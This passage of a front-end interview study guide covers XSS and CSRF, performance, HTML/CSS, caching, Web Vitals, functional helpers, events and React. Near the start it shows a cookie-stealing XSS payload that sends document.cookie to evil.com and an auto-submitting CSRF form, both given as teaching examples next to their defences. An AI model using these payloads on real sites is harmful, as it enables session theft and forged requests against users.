An attacker gets **their script** to run on your page, usually through user input rendered as HTML.

```js
// Comment: <img src=x onerror="fetch('https://evil.com?c=' + document.cookie)">
commentBox.innerHTML = comment; // ❌ the script runs for every visitor
```

**Prevent it:**
- Use `textContent`, not `innerHTML`. (React escapes output by default ✅; `dangerouslySetInnerHTML` bypasses that.)
- Sanitize HTML if you must render it (e.g. DOMPurify).
- `HttpOnly` cookies, so scripts can't steal the session.
- A Content-Security-Policy (CSP) header.

#### CSRF (Cross-Site Request Forgery)

A malicious site makes **your browser** send a request to a site you're logged into. The cookies go along automatically!

```html
<!-- on evil.com -->
<form action="https://bank.com/transfer" method="POST">...</form>
<script>document.forms[0].submit()</script>
```

**Prevent it:**
- `SameSite` cookies.
- CSRF tokens (a secret value the evil site can't know).
- Don't change data with `GET` requests.

| | XSS | CSRF |
|---|---|---|
| Attacker's trick | runs **their script** on your site | makes **your browser** send a request |
| Main defence | escape output, CSP | SameSite cookies, CSRF tokens |

### Performance toolbox ⚡

| Technique | What it does |
|---|---|
| Debounce / throttle | limits how often handlers run |
| Lazy-load images | `<img loading="lazy">` |
| Code splitting | load JS only when needed: `import()` / `React.lazy` |
| Event delegation | one listener instead of hundreds |
| `requestAnimationFrame` | run visual updates right before the next paint |
| Web Workers | run heavy CPU work on another thread so the UI doesn't freeze |
| Caching | HTTP cache headers, service workers |
| Minify + compress | smaller files (gzip / brotli) |

```js
// Web Worker: heavy work off the main thread
const worker = new Worker('heavy.js');
worker.postMessage(bigData);
worker.onmessage = (e) => console.log('result', e.data);
```

### ✅ Key takeaways

- The **DOM** is the page as a tree. Prefer `textContent` over `innerHTML`.
- Rendering: DOM + CSSOM → render tree → layout → paint → composite. **Reflow is expensive.**
- Use `defer` for app scripts.
- `localStorage` stores **strings only**; cookies are sent with **every request**.
- `fetch` **doesn't reject on HTTP errors**: check `res.ok`.
- CORS is enforced by the browser and fixed on the **server**.
- **XSS** = injected scripts; **CSRF** = forged requests using your cookies.

[⬆ Back to contents](#-contents)

---

## 13. HTML, CSS, Caching & Web Vitals

> **In one line:** experienced full-stack interviews still ask the basics: **semantic HTML, the box model, specificity, Flexbox vs Grid, responsive design, and how the browser caches and renders.**

🧪 **Practice:** `24-html-css/`  ·  📌 **Why here:** Completes the browser picture from the previous chapter. Needs no JS beyond the basics.

### Semantic HTML & HTML5 🏷️

Semantic tags describe **meaning**, not looks.

```html
<header>  <nav>  <main>  <article>  <section>  <aside>  <footer>  <figure>  <time>
```

| Why it matters | |
|---|---|
| **Accessibility** | screen readers navigate by landmarks |
| **SEO** | search engines understand the structure |
| Readability | `<nav>` is clearer than `<div class="nav">` |

| `<article>` | `<section>` | `<div>` |
|---|---|---|
| self-contained, makes sense alone (blog post, card) | a themed group with a heading | no meaning, just a box for styling |

**HTML5 features:** semantic tags, `<video>`/`<audio>`, `<canvas>`, `<svg>` inline, form types (`email`, `date`, `number`, `required`, `pattern`), `localStorage`/`sessionStorage`, Geolocation, Web Workers, WebSockets, `data-*` attributes, `<picture>`, `loading="lazy"`.

### The box model 📦

```
┌──────────── margin ────────────┐
│ ┌────────── border ──────────┐ │
│ │ ┌──────── padding ───────┐ │ │
│ │ │        content         │ │ │
│ │ └────────────────────────┘ │ │
│ └────────────────────────────┘ │
└────────────────────────────────┘
```

| `box-sizing: content-box` (default) | `box-sizing: border-box` ⭐ |
|---|---|
| `width` = content only; padding + border are **added** | `width` **includes** padding + border |
| `width:200px; padding:20px` → 240px wide | stays 200px |

```css
*, *::before, *::after { box-sizing: border-box; }
```

**Margin collapsing:** vertical margins of adjacent blocks merge into the **larger** one (not added). Doesn't happen in flex/grid containers.

`display`: `block` (full width, new line), `inline` (no width/height, flows in text), `inline-block` (flows but accepts width/height), `none` (removed from layout; `visibility:hidden` keeps the space).

### Specificity & the cascade 🎯

When rules conflict, the more **specific** selector wins. Count as **(IDs, classes, elements)**:

| Selector | Specificity |
|---|---|
| `p` | (0,0,1) |
| `.card` , `[type="text"]`, `:hover` | (0,1,0) |
| `#header` | (1,0,0) |
| `#nav .item a` | (1,1,1) |
| inline `style="..."` | beats all selectors |
| `!important` | beats everything (avoid) |

Ties → **the later rule wins**. `*` and `:where()` add 0. Inheritance: text properties (`color`, `font`) inherit; box properties (`margin`, `border`) don't.

```css
.btn.primary { }       /* (0,2,0) beats .btn (0,1,0) */
```

### Positioning 📍

| `position` | Relative to | In normal flow? |
|---|---|---|
| `static` (default) | — (`top/left` ignored) | ✅ |
| `relative` | **its own** normal spot | ✅ (space kept) |
| `absolute` | nearest **positioned ancestor** (not static) | ❌ |
| `fixed` | the **viewport** | ❌ (stays when scrolling) |
| `sticky` | scrolls normally, then **sticks** at a threshold | ✅ |

```css
.parent { position: relative; }
.badge  { position: absolute; top: 0; right: 0; }   /* corner of .parent */
.header { position: sticky; top: 0; }
```

`z-index` only works on positioned (or flex/grid child) elements, and only within its **stacking context** (created by `position + z-index`, `opacity < 1`, `transform`...).

**Centering (asked a lot):**

```css
.parent { display: flex; justify-content: center; align-items: center; }
.parent { display: grid; place-items: center; }
.child  { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); }
```

### Flexbox vs Grid 📐

| Flexbox | Grid |
|---|---|
| **one dimension** (row **or** column) | **two dimensions** (rows **and** columns) |
| content-first: items size themselves | layout-first: you define the tracks |
| navbars, toolbars, centering, card rows | page layouts, dashboards, galleries |

```css
/* Flexbox */
.nav { display: flex; justify-content: space-between; align-items: center; gap: 1rem; flex-wrap: wrap; }
.item { flex: 1 1 200px; }   /* grow shrink basis */

/* Grid */
.page {
  display: grid;
  grid-template-columns: 250px 1fr;
  grid-template-rows: auto 1fr auto;
  grid-template-areas: "header header" "sidebar main" "footer footer";
  gap: 1rem;
}
.cards { display: grid; grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap: 1rem; } /* responsive without media queries */
```

| Flex property | Axis |
|---|---|
| `justify-content` | **main** axis (row → horizontal) |
| `align-items` | **cross** axis |
| `flex-direction: column` | swaps them |

### Responsive design & media queries 📱

```html
<meta name="viewport" content="width=device-width, initial-scale=1">
```

```css
/* Mobile-first: base styles for small screens, then add for bigger */
.grid { display: grid; grid-template-columns: 1fr; }

@media (min-width: 768px)  { .grid { grid-template-columns: 1fr 1fr; } }
@media (min-width: 1200px) { .grid { grid-template-columns: repeat(4, 1fr); } }

@media (prefers-color-scheme: dark) { body { background: #111; } }
@media (prefers-reduced-motion: reduce) { * { animation: none; } }
```

| Technique | |
|---|---|
| **Mobile-first** | `min-width` queries; simpler, faster on phones |
| Fluid units | `%`, `vw/vh`, `rem` (root font size), `em` (parent), `fr` |
| `clamp()` | `font-size: clamp(1rem, 2.5vw, 2rem)` (min, preferred, max) |
| Responsive images | `srcset`, `<picture>`, `max-width: 100%` |
| Container queries | `@container (min-width: 400px)`: style by **parent** size, not viewport |

### DOM vs BOM 🌳

| DOM (Document Object Model) | BOM (Browser Object Model) |
|---|---|
| the **page content** as a tree | the **browser** around the page |
| `document.querySelector`, `createElement` | `window`, `location`, `history`, `navigator`, `screen`, `setTimeout`, `localStorage` |
| standardised (W3C/WHATWG) | historically browser-specific |

### Lazy loading 💤

```html
<img src="photo.webp" loading="lazy" width="600" height="400" alt="...">   <!-- native -->
<iframe src="..." loading="lazy"></iframe>
```

```js
// Custom: IntersectionObserver (infinite scroll, animations, lazy components)
const io = new IntersectionObserver(entries => {
  entries.forEach(e => { if (e.isIntersecting) { e.target.src = e.target.dataset.src; io.unobserve(e.target); } });
});
document.querySelectorAll('img[data-src]').forEach(img => io.observe(img));
```

JS: `import()` dynamic imports, `React.lazy` route splitting. ⚠️ Don't lazy-load the **hero image** (above the fold): it hurts LCP.

### Browser caching 🗂️

| Header | Meaning |
|---|---|
| `Cache-Control: max-age=31536000, immutable` | cache 1 year, don't revalidate. For **hashed** files (`app.3f2a.js`) |
| `Cache-Control: no-cache` | may store, but **revalidate** every time |
| `Cache-Control: no-store` | never store (sensitive data) |
| `private` / `public` | only the browser / also CDNs and proxies |
| `ETag` + `If-None-Match` | "has this version changed?" → **304 Not Modified** (no body) |
| `Last-Modified` + `If-Modified-Since` | same idea, by date |

**Typical setup:** `index.html` → `no-cache` (always get the latest, it points to new bundles); `app.[hash].js` → 1 year `immutable`. A new deploy = new hash = new URL = no stale files.

Other layers: **Service Worker** cache (offline/PWA), CDN cache, memory/disk cache.

### Same-origin policy 🚧

**Origin = protocol + host + port.**

| URL vs `https://app.com` | Same origin? |
|---|---|
| `https://app.com/page` | ✅ |
| `http://app.com` | ❌ protocol |
| `https://api.app.com` | ❌ host |
| `https://app.com:8080` | ❌ port |

The browser **blocks scripts from reading** responses from another origin, unless the server allows it with **CORS** headers. Protects users: `evil.com` can't read your Gmail via `fetch`. Embedding (`<img>`, `<script>`, `<link>`) cross-origin is allowed.

### Web accessibility (a11y) ♿

| Practice | |
|---|---|
| Semantic elements | `<button>` not `<div onclick>` (keyboard + screen reader support for free) |
| `alt` text | describes images; `alt=""` for decorative ones |
| Labels | `<label for="email">` tied to inputs |
| Keyboard | everything usable with Tab/Enter/Esc; visible `:focus` styles; focus trap in modals |
| Colour contrast | at least **4.5:1** for normal text |
| ARIA | `aria-label`, `aria-expanded`, `role="dialog"`, `aria-live` for updates; **no ARIA is better than bad ARIA** |
| Headings | logical order `h1 → h2 → h3` |

Standard: **WCAG 2.1/2.2 AA**. Tools: Lighthouse, axe DevTools, screen readers (NVDA, VoiceOver).

### Core Web Vitals ⚡

| Metric | Measures | Good | Improve by |
|---|---|---|---|
| **LCP**: Largest Contentful Paint | **loading**: when the main content appears | ≤ **2.5 s** | optimise/preload the hero image, CDN, SSR, fast server (TTFB), remove render-blocking CSS/JS |
| **INP**: Interaction to Next Paint (replaced FID in 2024) | **responsiveness** to clicks/typing | ≤ **200 ms** | less JS, split long tasks, web workers, `useTransition`, debounce |
| **CLS**: Cumulative Layout Shift | **visual stability** (things jumping) | ≤ **0.1** | set `width/height` on images, reserve space for ads/embeds, `font-display: swap` + matching fallback fonts |

Also: **TTFB** (server response time), **FCP** (first content). Measure with Lighthouse, PageSpeed Insights, Chrome DevTools Performance tab, the `web-vitals` library for real users.

### ✅ Key takeaways

- Semantic HTML → accessibility + SEO.
- Use `box-sizing: border-box`. Specificity = (IDs, classes, elements); later rule wins ties.
- `absolute` is relative to the nearest positioned ancestor; `fixed` to the viewport.
- Flexbox = 1D, Grid = 2D. Mobile-first `min-width` media queries.
- Hashed assets cached forever; `index.html` revalidated.
- Core Web Vitals: LCP ≤ 2.5 s, INP ≤ 200 ms, CLS ≤ 0.1.

[⬆ Back to contents](#-contents)

---

# Part 6: Patterns Interviewers Love

## 14. Currying, Compose, Debounce & Throttle

> **In one line:** build smarter functions out of existing ones: pre-fill their arguments, chain them, or control how often they run.

🧪 **Practice:** `05-functional/`  ·  📌 **Why here:** Combines closures (Chapter 7), `apply` (Chapter 6) and timers (Chapter 10).

### Currying 🍛

**Currying** turns `f(a, b, c)` into `f(a)(b)(c)`: one argument at a time.

```js
// Normal
const add = (a, b, c) => a + b + c;
add(1, 2, 3); // 6

// Curried
const curriedAdd = (a) => (b) => (c) => a + b + c;
curriedAdd(1)(2)(3); // 6
```

#### Why bother?

You can **pre-fill** arguments to make specialised functions:

```js
const log = (level) => (message) => console.log(`[${level}] ${message}`);

const error = log('ERROR');
const info = log('INFO');

error('Disk full');   // [ERROR] Disk full
info('Server up');    // [INFO] Server up
```

#### A generic `curry` helper

It keeps collecting arguments until there are enough (`fn.length`), then calls the function:

```js
function curry(fn) {
  return function curried(...args) {
    if (args.length >= fn.length) return fn(...args);  // enough → run
    return (...more) => curried(...args, ...more);     // not yet → wait for more
  };
}

const add3 = curry((a, b, c) => a + b + c);
add3(1)(2)(3); // 6
add3(1, 2)(3); // 6
```

### Compose & pipe 🔗

Combine small functions into a bigger one.

```js
const trim = (s) => s.trim();
const lower = (s) => s.toLowerCase();
const exclaim = (s) => s + '!';
```

Without helpers it reads inside-out 😵:

```js
exclaim(lower(trim('  HELLO  '))); // 'hello!'
```

#### `pipe`: left to right (reads like steps)

```js
const shout = pipe(trim, lower, exclaim);
shout('  HELLO  '); // 'hello!'
```

#### `compose`: right to left (like math: f(g(x)))

```js
const shout = compose(exclaim, lower, trim);
```

Both are a one-line `reduce`:

```js
const pipe = (...fns) => (x) => fns.reduce((acc, fn) => fn(acc), x);
const compose = (...fns) => (x) => fns.reduceRight((acc, fn) => fn(acc), x);
```

### Debounce ⏳

> **Wait until the user stops, then run once.**

Problem: a search box calls the API on **every keystroke**. Typing "hello" = 5 requests 😩.

Debounce: wait until there's been **no new call for X ms**, then run.

```
Keystrokes:  h  e  l  l  o  ............
Timer:       ↻  ↻  ↻  ↻  ↻ ── 300ms ──▶ 🔥 search('hello')
```

Each new call **resets the timer**.

```js
function debounce(fn, wait) {
  let timer;
  return function (...args) {
    clearTimeout(timer);                              // cancel the previous plan
    timer = setTimeout(() => fn.apply(this, args), wait); // plan a new one
  };
}

const search = debounce((text) => fetchResults(text), 300);
input.addEventListener('input', (e) => search(e.target.value));
```

**Use for:** search inputs, auto-save, window resize "when done".

### Throttle 🚦

> **Run at most once every X ms, no matter how often it's called.**

Problem: the `scroll` event fires **dozens of times per second**.

```
Scroll events: ||||||||||||||||||||||||||||||||
Throttled:     🔥 ......... 🔥 ......... 🔥 ...
               |←  100ms  →|←  100ms  →|
```

```js
function throttle(fn, wait) {
  let waiting = false;
  return function (...args) {
    if (waiting) return;          // too soon, ignore
    fn.apply(this, args);         // run now
    waiting = true;
    setTimeout(() => (waiting = false), wait); // open the gate later
  };
}

window.addEventListener('scroll', throttle(updateNavbar, 100));
```

**Use for:** scroll, mouse move, game controls, rate-limited buttons.

### Debounce vs throttle

| | Debounce | Throttle |
|---|---|---|
| Runs | **once**, after calls stop | **regularly**, every X ms |
| Analogy | Lift door waits until people stop entering 🛗 | Traffic light lets cars go every X sec 🚦 |
| Use for | search box, auto-save | scroll, resize, mousemove |

### ✅ Key takeaways

- Functions are values: pass them, return them, store them.
- **Higher-order function** = takes or returns a function.
- **Pure** = same input → same output, no side effects.
- **Currying** = one argument at a time, so you can pre-fill.
- **pipe/compose** = chain small functions into one.
- **Debounce** = wait for silence. **Throttle** = limit the rate.

[⬆ Back to contents](#-contents)

---

## 15. Events, EventEmitter & LRU Cache

> **In one line:** an event system lets one part of the code say *"this happened!"* and any number of other parts react, without knowing about each other.

🧪 **Practice:** `08-patterns/`  ·  📌 **Why here:** Uses the DOM (Chapter 12) plus callbacks, closures, classes and `Map`.

### The observer pattern 📢

Like a YouTube channel:

- You **subscribe** (`on`)
- The channel **publishes** a video (`emit`)
- Every subscriber gets **notified**
- You can **unsubscribe** (`off`)

The channel doesn't need to know who you are. That's **loose coupling**.

JS uses this pattern everywhere: DOM events, Node's `EventEmitter`, Redux, WebSockets.

### DOM events in the browser 🖱️

#### Listening

```js
const button = document.querySelector('#buy');

function handleClick(event) {
  console.log('clicked!', event.target);
}

button.addEventListener('click', handleClick);    // subscribe
button.removeEventListener('click', handleClick); // unsubscribe
```

> ⚠️ To remove a listener, pass the **same function reference**. An inline arrow can't be removed later.

#### The `event` object

| Property / method | What it does |
|---|---|
| `event.target` | the element that was **actually** clicked |
| `event.currentTarget` | the element the listener is **attached to** |
| `event.preventDefault()` | stop the browser's default action (form submit, link navigation) |
| `event.stopPropagation()` | stop the event from travelling further |

### Event propagation (very common interview topic) 🎯

When you click a button inside a div inside the body, **all of them** get a chance to handle the click. The event travels in 3 phases:

```
        1. CAPTURE ⬇️              3. BUBBLE ⬆️
        ─────────────              ───────────
          document                   document
             │                          ▲
           body                       body
             │                          ▲
            div                        div
             │                          ▲
             └──────▶ 2. TARGET: button ┘
```

1. **Capturing:** from the top down to the target.
2. **Target:** at the clicked element.
3. **Bubbling:** from the target back **up** to the top.

By default, listeners run in the **bubbling** phase.

```js
div.addEventListener('click', () => console.log('div'));
button.addEventListener('click', () => console.log('button'));

// Click the button →
// button
// div       ← the event bubbled up
```

To listen during capture instead:

```js
div.addEventListener('click', handler, { capture: true });
```

#### Stopping it

```js
button.addEventListener('click', (e) => {
  e.stopPropagation(); // div won't hear about this click
});
```

### Event delegation ⭐

**Problem:** a list with 1000 items. Adding 1000 listeners is slow, and new items need new listeners.

**Solution:** put **one** listener on the parent. Clicks bubble up to it, and `event.target` tells you which item was clicked.

```html
<ul id="todo-list">
  <li data-id="1">Buy milk</li>
  <li data-id="2">Study JS</li>
</ul>
```

```js
document.querySelector('#todo-list').addEventListener('click', (e) => {
  const item = e.target.closest('li');   // the li that was clicked (or contains the click)
  if (!item) return;
  console.log('clicked todo', item.dataset.id);
});
```

✅ One listener. ✅ Works for items added later. ✅ Less memory.

> 🗣️ "Event delegation uses bubbling: attach one listener to a parent and use `event.target` to find which child was clicked."

### Node's EventEmitter 🟢

Node has the same pattern built in:

```js
const EventEmitter = require('node:events');

const shop = new EventEmitter();

shop.on('order', (item, qty) => {
  console.log(`📦 Ship ${qty} × ${item}`);
});
shop.on('order', (item) => {
  console.log(`📧 Email receipt for ${item}`);
});
shop.once('order', () => {
  console.log('🎉 First order ever!');  // runs only once
});

shop.emit('order', 'book', 2);
// 📦 Ship 2 × book
// 📧 Email receipt for book
// 🎉 First order ever!

shop.emit('order', 'pen', 1);
// 📦 Ship 1 × pen
// 📧 Email receipt for pen
```

Streams, HTTP servers and sockets in Node are all EventEmitters underneath.

#### How it works inside (you'll build this)

It's just an object mapping **event name → list of functions**:

```js
{
  order: [shipFn, emailFn],
  cancel: [refundFn],
}
```

- `on` → push the function into the list
- `off` → remove it from the list
- `emit` → loop over the list and call each one with the arguments
- `once` → wrap the function so it removes itself after the first run

### LRU cache 🗂️

**LRU = Least Recently Used.** A cache with a size limit. When it's full, throw out the item that hasn't been used for the longest time.

Think of your phone's **recent apps**: open an app → it moves to the front. Too many → the oldest one closes.

```
capacity = 3

put A      [A]
put B      [A, B]
put C      [A, B, C]
get A      [B, C, A]     ← A used, moves to the "recent" end
put D      [C, A, D]     ← full! B was least recent → evicted
```

#### The JS trick: `Map` keeps insertion order

- **Use a key** → delete it and set it again (moves it to the end).
- **Evict** → the **first** key in the Map is the oldest.

```js
map.delete(key);
map.set(key, value);                    // now the most recent

const oldest = map.keys().next().value; // least recent
```

Both operations are **O(1)**: fast no matter how big the cache is.

> 🗣️ Follow-up: *"Without Map?"* → a hash map plus a **doubly linked list**. Move nodes to the head when used; remove from the tail when full.

### ✅ Key takeaways

- **Observer pattern** = subscribe / emit / unsubscribe, with loose coupling.
- DOM events go **capture ⬇️ → target → bubble ⬆️**. Listeners default to bubbling.
- `preventDefault` stops the browser's action; `stopPropagation` stops the travel.
- **Event delegation** = one listener on the parent + `event.target`.
- **EventEmitter** = a map of event name → list of listeners.
- **LRU cache** = evict the least recently used; `Map` order makes it easy.

[⬆ Back to contents](#-contents)

---

# Part 7: React

## 16. React

> **In one line:** you describe **what** the UI should look like for the current state, and React figures out **how** to update the page.

🧪 **Practice:** `13-react/`  ·  📌 **Why here:** Uses almost everything: closures (stale state), references (immutability), events, promises and modules.

### Core ideas 💡

- **Declarative:** describe the result; React handles the DOM.
- **Components:** UI is built from small, reusable functions.
- **One-way data flow:** data goes **down** (parent → child) through props.
- **UI = f(state):** same state → same UI.

```jsx
function Welcome({ name }) {
  return <h1>Hello, {name}</h1>;
}

<Welcome name="Ana" />
```

### JSX 🧩

JSX looks like HTML but is **JavaScript**. It compiles to function calls:

```jsx
<h1 className="title">Hi {name}</h1>
// becomes roughly:
jsx('h1', { className: 'title', children: ['Hi ', name] })  // (older: React.createElement)
```

Rules:
- Return **one root** element (use a Fragment `<>...</>` to avoid extra divs).
- `className` not `class`, `htmlFor` not `for`, camelCase events (`onClick`).
- `{}` holds **expressions** only: no `if` or `for` inside. Use a ternary, `&&`, or `map`.

```jsx
{isLoggedIn ? <Logout /> : <Login />}
{items.length > 0 && <List items={items} />}
{items.map((item) => <Item key={item.id} {...item} />)}
```

> ⚠️ `{count && <p>New!</p>}` renders **`0`** when `count` is 0. Use `{count > 0 && ...}`.

### Virtual DOM & reconciliation 🔄

Changing the real DOM is slow. React keeps a lightweight **virtual DOM**: a JS object copy of the UI.

```
State changes
   ↓
Component re-runs → new virtual DOM
   ↓
DIFF: compare with the previous virtual DOM   ← "reconciliation"
   ↓
Apply ONLY the differences to the real DOM    ← "commit"
```

#### The diffing rules

1. **Different element type** (`<div>` → `<span>`, `<A>` → `<B>`) → throw away the old subtree and build a new one (state is lost).
2. **Same type** → keep the DOM node and update only the changed attributes.
3. **Lists** → match items using **`key`**.

### Keys 🔑

Keys tell React **which item is which** between renders.

```jsx
{todos.map((todo) => <TodoItem key={todo.id} todo={todo} />)} // ✅ stable unique id
```

#### Why not the index?

```
Before:  [0: Apple] [1: Banana] [2: Cherry]
Delete Apple:
After:   [0: Banana] [1: Cherry]
```

With `key={index}`, React thinks item **0** still exists (it just "changed" from Apple to Banana), and item **2** was deleted. Any state inside the items (input text, checkboxes) ends up on the **wrong rows** 🐛.

> ✅ Index keys are OK only if the list never reorders, filters or has items inserted.

Bonus trick: changing a component's `key` **resets** it completely: `<Form key={userId} />`.

### Props vs state

| | Props | State |
|---|---|---|
| Comes from | the parent | the component itself |
| Can the component change it? | ❌ read-only | ✅ via its setter |
| Changing it causes a re-render? | when the parent passes new props | ✅ |

**Lifting state up:** when two siblings need the same data, move the state to their **closest common parent** and pass it down.

### `useState` 🎛️

```jsx
const [count, setCount] = useState(0);
```

#### State updates are NOT immediate

```jsx
function handleClick() {
  setCount(count + 1);
  console.log(count); // still the OLD value!
}
```

`setCount` **schedules** a re-render. `count` is a constant for this render: it never changes inside it.

#### Batching & functional updates

```jsx
// ❌ all three read the same `count` (say 0) → result: 1
setCount(count + 1);
setCount(count + 1);
setCount(count + 1);

// ✅ each gets the latest value → result: 3
setCount((c) => c + 1);
setCount((c) => c + 1);
setCount((c) => c + 1);
```

> ✅ **If the new state depends on the old state, use the function form.**

React 18+ **batches** all updates in the same event (even in timeouts and promises) into **one** re-render.

#### Never mutate state

React compares by **reference**. Same reference = "nothing changed" = no re-render.

```jsx
// ❌ mutation: same array, React may skip the update
items.push(newItem);
setItems(items);

// ✅ new array / object
setItems([...items, newItem]);                           // add
setItems(items.filter((i) => i.id !== id));              // remove
setItems(items.map((i) => (i.id === id ? { ...i, done: true } : i))); // update
setUser({ ...user, address: { ...user.address, city: 'Pune' } });     // nested
```

#### Lazy initial state

```jsx
const [data, setData] = useState(() => expensiveCompute()); // runs only on the first render
```

### When does a component re-render? 🔁

1. Its **state** changes.
2. Its **parent re-renders** (even if the props didn't change!).
3. A **context** it uses changes.

> 💡 "Re-render" means the function runs again. The real DOM is touched **only** where the output differs.

### `useEffect` ⚡

For **side effects**: fetching, subscriptions, timers, manual DOM work. It runs **after** React paints the screen.

```jsx
useEffect(() => {
  // effect
  return () => {
    // cleanup (optional)
  };
}, [dependencies]);
```

#### The dependency array

| Deps | Runs |
|---|---|
| none: `useEffect(fn)` | after **every** render |
| `[]` | once, after the first render (mount) |
| `[a, b]` | after mount and whenever `a` or `b` changes |

#### Cleanup

Runs **before the effect runs again**, and on **unmount**.

```jsx
useEffect(() => {
  const id = setInterval(() => setSeconds((s) => s + 1), 1000);
  return () => clearInterval(id); // ✅ no leak
}, []);
```

#### Fetching data the safe way

```jsx
useEffect(() => {
  const controller = new AbortController();

  fetch(`/api/users/${id}`, { signal: controller.signal })
    .then((res) => res.json())
    .then(setUser)
    .catch((err) => {
      if (err.name !== 'AbortError') setError(err);
    });

  return () => controller.abort(); // id changed or unmounted → cancel the old request
}, [id]);
```

This avoids **race conditions**, where an old, slow response overwrites a newer one.

#### Why does my effect run twice? 🤔

In development, `<StrictMode>` mounts, unmounts and re-mounts each component to help you find **missing cleanups**. It doesn't happen in production.

#### `useLayoutEffect`

Same as `useEffect`, but runs **before** the browser paints. Use it to measure the DOM and avoid flicker. Rarely needed.

#### ❌ You might not need an effect

```jsx
// ❌ deriving state with an effect
const [fullName, setFullName] = useState('');
useEffect(() => setFullName(first + ' ' + last), [first, last]);

// ✅ just compute it during render
const fullName = first + ' ' + last;
```

### Stale closures 🥶

Every render has its **own** props and state. A function created in render 1 sees render 1's values forever.

```jsx
function Counter() {
  const [count, setCount] = useState(0);

  useEffect(() => {
    const id = setInterval(() => {
      setCount(count + 1); // ❌ `count` is always 0 here → stuck at 1
    }, 1000);
    return () => clearInterval(id);
  }, []); // effect only created once, during render 1
}
```

**Fixes:** `setCount((c) => c + 1)`, or add `count` to the deps, or keep the latest value in a ref.

### `useRef` 📌

A box `{ current: value }` that **persists across renders** and **does not cause a re-render** when changed.

```jsx
// 1. Access a DOM element
const inputRef = useRef(null);
<input ref={inputRef} />;
inputRef.current.focus();

// 2. Keep a mutable value (timer ids, previous values, render counts)
const timerRef = useRef(null);
timerRef.current = setTimeout(...);
```

| | `useState` | `useRef` |
|---|---|---|
| Changing it re-renders | ✅ | ❌ |
| Value updates | on the next render | immediately |
| Use for | what's shown on screen | DOM nodes, timers, "behind the scenes" values |

### Performance: `memo`, `useMemo`, `useCallback` 🚀

#### `React.memo`: skip re-rendering if the props are the same

```jsx
const Row = React.memo(function Row({ item, onSelect }) { ... });
```

It compares props **shallowly** (`===` per prop). Here's the catch:

```jsx
function List() {
  const handleSelect = (id) => { ... }; // ❌ new function every render
  return <Row item={item} onSelect={handleSelect} />; // so memo never helps
}
```

#### `useCallback`: keep the same function between renders

```jsx
const handleSelect = useCallback((id) => { ... }, []); // ✅ same reference
```

#### `useMemo`: cache an expensive **value**

```jsx
const sorted = useMemo(() => bigList.toSorted(compare), [bigList]);
```

| Hook | Caches | Use when |
|---|---|---|
| `React.memo` | a component's render | it re-renders often with the same props |
| `useMemo` | a computed **value** | the calculation is expensive, or an object/array is passed to a memo child |
| `useCallback` | a **function** | it's passed to a memo child or used as an effect dependency |

> ⚠️ Don't wrap everything: memoization has a cost too. Measure first (React DevTools Profiler). The **React Compiler** can now add memoization automatically.

### Context & prop drilling 🌊

**Prop drilling** = passing props through many components that don't need them, just to reach a deep child.

**Context** lets any child read a value directly:

```jsx
const ThemeContext = createContext('light');

function App() {
  const [theme, setTheme] = useState('dark');
  return (
    <ThemeContext.Provider value={{ theme, setTheme }}>
      <Page />
    </ThemeContext.Provider>
  );
}

function Button() {
  const { theme } = useContext(ThemeContext); // no props needed
  return <button className={theme}>OK</button>;
}
```

> ⚠️ When the context value changes, **every** component using it re-renders. Split contexts and memoize the value object.

Good for: theme, logged-in user, language. Not great for fast-changing data.

### `useReducer` & Redux 🗃️

#### `useReducer`: for complex state logic

```jsx
function reducer(state, action) {
  switch (action.type) {
    case 'add':    return [...state, action.todo];
    case 'remove': return state.filter((t) => t.id !== action.id);
    default:       return state;
  }
}

const [todos, dispatch] = useReducer(reducer, []);
dispatch({ type: 'add', todo: { id: 1, text: 'Learn React' } });
```

#### Redux flow

```
UI ──dispatch(action)──▶ Reducer(state, action) ──▶ new State ──▶ UI re-renders
```

- **Store:** one central state object.
- **Action:** `{ type: 'cart/add', payload: item }`, describing what happened.
- **Reducer:** a **pure** function `(state, action) => newState`.
- **Redux Toolkit** (RTK) is the modern way: `createSlice`, Immer built in, and RTK Query for fetching.

#### Which one?

| Need | Use |
|---|---|
| Local UI state | `useState` |
| Complex local logic | `useReducer` |
| A few global values (theme, user) | Context |
| Large shared app state, devtools, middleware | Redux Toolkit / Zustand |
| **Server data** (fetching, caching, refetching) | TanStack Query / RTK Query |

### Forms: controlled vs uncontrolled 📝

```jsx
// Controlled: React state is the source of truth
const [email, setEmail] = useState('');
<input value={email} onChange={(e) => setEmail(e.target.value)} />

// Uncontrolled: the DOM holds the value; read it with a ref when needed
const emailRef = useRef();
<input defaultValue="" ref={emailRef} />
// on submit: emailRef.current.value
```

| | Controlled | Uncontrolled |
|---|---|---|
| Source of truth | React state | the DOM |
| Instant validation / formatting | ✅ easy | harder |
| Re-renders on every keystroke | yes | no |

### Custom hooks & the rules of hooks 🪝

A **custom hook** is a function starting with `use` that calls other hooks, so you can **reuse logic**.

```jsx
function useWindowWidth() {
  const [width, setWidth] = useState(window.innerWidth);
  useEffect(() => {
    const onResize = () => setWidth(window.innerWidth);
    window.addEventListener('resize', onResize);
    return () => window.removeEventListener('resize', onResize);
  }, []);
  return width;
}

const width = useWindowWidth(); // in any component
```

#### Rules of hooks

1. Only call hooks at the **top level**: not inside `if`, loops or nested functions.
2. Only call hooks from **React components or custom hooks**.

**Why?** React identifies each hook by its **call order**. A hook inside an `if` changes the order between renders, so the state gets mixed up.

### Class lifecycle ↔ hooks 🔁

| Class component | Hooks equivalent |
|---|---|
| `constructor` / `this.state` | `useState` |
| `componentDidMount` | `useEffect(fn, [])` |
| `componentDidUpdate` | `useEffect(fn, [deps])` |
| `componentWillUnmount` | the cleanup returned from `useEffect` |
| `shouldComponentUpdate` | `React.memo` |
| `componentDidCatch` | ❌ no hook: still needs a class (error boundary) |

### More must-know features 🧰

#### Error boundaries

Catch render errors in the components below them and show a fallback UI instead of a blank screen.

```jsx
class ErrorBoundary extends React.Component {
  state = { hasError: false };
  static getDerivedStateFromError() { return { hasError: true }; }
  componentDidCatch(error, info) { logError(error, info); }
  render() {
    return this.state.hasError ? <h2>Something went wrong.</h2> : this.props.children;
  }
}
```

They **don't** catch errors in event handlers, async code (timeouts, fetch), or the boundary itself. (Libraries like `react-error-boundary` wrap this for you.)

#### Code splitting: `lazy` + `Suspense`

```jsx
const Settings = React.lazy(() => import('./Settings'));

<Suspense fallback={<Spinner />}>
  <Settings />
</Suspense>
```

#### Portals

Render a child somewhere else in the DOM (modals, tooltips), while events still bubble through the React tree:

```jsx
createPortal(<Modal />, document.getElementById('modal-root'));
```

